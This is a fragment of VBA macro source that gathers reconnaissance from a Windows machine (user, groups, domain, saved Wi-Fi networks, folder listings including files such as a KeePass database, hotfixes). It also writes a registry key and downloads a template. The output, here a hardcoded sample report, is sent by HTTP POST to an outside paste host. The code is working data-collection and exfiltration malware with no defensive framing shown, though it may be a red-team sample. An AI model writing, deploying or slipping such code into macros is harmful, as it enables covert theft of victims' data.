    Exit Function

ErrHandler:
    DownloadTemplate = "  (error: " & Err.Description & ")" & vbCrLf
End Function



' ============================================================
'  HTTP POST (MSXML2)
' ============================================================

Private Function JsonEscape(ByVal s As String) As String
    s = Replace$(s, "\", "\\")
    s = Replace$(s, """", "\""")
    s = Replace$(s, vbCr, "\r")
    s = Replace$(s, vbLf, "\n")
    s = Replace$(s, vbTab, "\t")
    JsonEscape = s
End Function

Private Function HttpPostJson(ByVal url As String, ByVal jsonBody As String) As String
    Dim http As Object

    On Error GoTo ErrHandler
    Set http = CreateObject("MSXML2.ServerXMLHTTP.6.0")
    http.Open "POST", url, False
    http.setRequestHeader "Content-Type", "application/json"
    http.send jsonBody

    HttpPostJson = http.responseText
    Exit Function

ErrHandler:
    HttpPostJson = "{""error"":""" & Err.Description & """}"
End Function

' ============================================================
'  Entry Point
' ============================================================

Public Sub Main()
    Dim s As String

    s = String$(50, "=") & vbCrLf
    s = s & "  SYSTEM INFORMATION" & vbCrLf
    s = s & String$(50, "=") & vbCrLf & vbCrLf

    s = s & "[USER]" & vbCrLf
    s = s & "  " & GetLoggedInUser() & vbCrLf
    s = s & "  Groups:" & vbCrLf
    s = s & GetUserGroups() & vbCrLf

    s = s & "[DOMAIN]" & vbCrLf
    s = s & "  " & GetLoggedInDomain() & vbCrLf & vbCrLf

    s = s & "[SAVED WI-FI NETWORKS]" & vbCrLf
    s = s & GetWifiNetworks() & vbCrLf & vbCrLf

    s = s & "[CONTENTS DESKTOP]" & vbCrLf
    s = s & ListFolder(Environ$("USERPROFILE") & "\Desktop") & vbCrLf

    
    s = s & "[CONTENTS DOCUMENTS]" & vbCrLf
    s = s & ListFolder(Environ$("USERPROFILE") & "\Documents") & vbCrLf

    s = s & "[CONTENTS DOWNLOADS]" & vbCrLf
    s = s & ListFolder(Environ$("USERPROFILE") & "\Downloads") & vbCrLf

    s = s & "[INSTALLED HOTFIXES]" & vbCrLf
    s = s & GetHotfixes() & vbCrLf

    s = s & "[REGISTRY KEY]" & vbCrLf
    s = s & CreateRegKey() & vbCrLf

    
    s = s & "[DOWNLOAD TEMPLATE]" & vbCrLf
    s = s & DownloadTemplate() & vbCrLf
    

    s = s & String$(50, "=")

    Debug.Print s
    s = ""
    s = s & "==================================================" & vbCrLf
    s = s & "  SYSTEM INFORMATION" & vbCrLf
    s = s & "==================================================" & vbCrLf
    s = s & "" & vbCrLf
    s = s & "[USER]" & vbCrLf
    s = s & "  jjabram" & vbCrLf
    s = s & "  Groups:" & vbCrLf
    s = s & "    DOMAIN\None" & vbCrLf
    s = s & "    Everyone" & vbCrLf
    s = s & "    NT AUTHORITY\Local account and member of Administrators group" & vbCrLf
    s = s & "    BUILTIN\Administrators" & vbCrLf
    s = s & "    BUILTIN\Users" & vbCrLf
    s = s & "    NT AUTHORITY\INTERACTIVE" & vbCrLf
    s = s & "    CONSOLE LOGON" & vbCrLf
    s = s & "    NT AUTHORITY\Authenticated Users" & vbCrLf
    s = s & "    NT AUTHORITY\This Organization" & vbCrLf
    s = s & "    NT AUTHORITY\Local account" & vbCrLf
    s = s & "    NT AUTHORITY\LogonSessionId_0_153392" & vbCrLf
    s = s & "    LOCAL" & vbCrLf
    s = s & "    NT AUTHORITY\NTLM Authentication" & vbCrLf
    s = s & "    Mandatory Label\Medium Mandatory Level" & vbCrLf
    s = s & "" & vbCrLf
    s = s & "[DOMAIN]" & vbCrLf
    s = s & "  WORKGROUP  (Workgroup)" & vbCrLf
    s = s & "" & vbCrLf
    s = s & "[SAVED WI-FI NETWORKS]" & vbCrLf
    s = s & "  thebestwifi" & vbCrLf
    s = s & "  Guest Wi-Fi" & vbCrLf
    s = s & "" & vbCrLf
    s = s & "" & vbCrLf
    s = s & "[CONTENTS DESKTOP]" & vbCrLf
    s = s & "  desktop.ini" & vbCrLf
    s = s & "" & vbCrLf
    s = s & "[CONTENTS DOCUMENTS]" & vbCrLf
    s = s & "  Custom Office Templates/" & vbCrLf
    s = s & "  My Music/" & vbCrLf
    s = s & "  My Pictures/" & vbCrLf
    s = s & "  My Videos/" & vbCrLf
    s = s & "  WindowsPowerShell/" & vbCrLf
    s = s & "  desktop.ini" & vbCrLf
    s = s & "" & vbCrLf
    s = s & "[CONTENTS DOWNLOADS]" & vbCrLf
    s = s & "  desktop.ini" & vbCrLf
    s = s & "  Passwords.docx" & vbCrLf
    s = s & "  MySecretSafe.kdbx" & vbCrLf
    s = s & "" & vbCrLf
    s = s & "==================================================" & vbCrLf

    Dim jsonBody As String
    jsonBody = "{""title"":""" & Format$(Now, "yyyy-mm-dd hh:nn:ss") & _
               """,""content"":""" & JsonEscape(s) & """}"
    HttpPostJson "https://pastes.stelter.workers.dev/", jsonBody
End Sub

```